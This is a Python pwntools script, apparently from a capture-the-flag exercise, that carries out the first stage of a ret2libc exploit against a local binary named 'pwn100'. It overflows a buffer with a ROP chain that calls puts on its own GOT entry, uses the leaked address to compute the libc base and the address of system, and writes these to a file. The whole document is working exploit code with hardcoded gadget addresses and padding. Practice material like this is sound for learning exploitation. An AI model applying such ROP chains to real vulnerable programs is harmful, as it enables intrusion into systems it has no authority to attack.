from pwn import *
context.arch = 'amd64'
context.log_level = 'info'
print('='*60); print('步骤1：puts(puts@got) 泄露 libc'); print('='*60)
p = process('./pwn100', aslr=False)
libc = ELF(p.libc.path)
pop_rdi=0x400763; puts_plt=0x400500; puts_got=0x601018; main=0x4006b8; OFF=0x48
payload1 = b'A'*OFF + p64(pop_rdi)+p64(puts_got)+p64(puts_plt)+p64(main)
payload1 = payload1.ljust(0xc8,b'\x00')
p.send(payload1)
p.recvuntil(b'bye~\n')
leak = p.recvline().strip()
puts_addr = u64(leak.ljust(8,b'\x00'))
libc_base = puts_addr - libc.symbols['puts']
system_addr = libc_base + libc.symbols['system']
print('leak        =', leak)
print('puts_addr   =', hex(puts_addr))
print('libc_base   =', hex(libc_base), '(末三位000=页对齐)')
print('system_addr =', hex(system_addr))
open('pwn100_libc.txt','w').write('%x %x %x\n' % (puts_addr,libc_base,system_addr))
print('已保存 pwn100_libc.txt')
p.close()
